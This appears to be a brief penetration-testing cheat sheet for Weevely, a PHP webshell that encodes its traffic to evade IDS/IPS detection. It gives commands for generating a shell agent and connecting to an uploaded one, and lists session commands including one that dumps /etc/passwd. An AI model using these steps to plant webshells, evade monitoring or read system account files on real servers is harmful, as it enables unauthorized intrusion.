# Weevely - Encrypted PHP Webshell

## What is Weevely?
Weevely is a PHP webshell tool used in penetration testing that 
uses obfuscation and encoding to evade IDS/IPS detection. Unlike 
simple one-liner webshells that send commands and output in 
plaintext, Weevely encodes all traffic making it significantly 
harder to detect in network captures.

## Generating an Agent
```bash
weevely-fixed generate  
```
Example:
```bash
weevely-fixed generate PASSWORD F
```

## Connecting to the Agent
```bash
weevely-fixed http:///upload/file
```

## Useful Commands in a Weevely Session
```bash
id                    # show current user and groups
whoami                # show current user
cat /etc/passwd       # dump passwd file
:help                 # list all weevely modules
```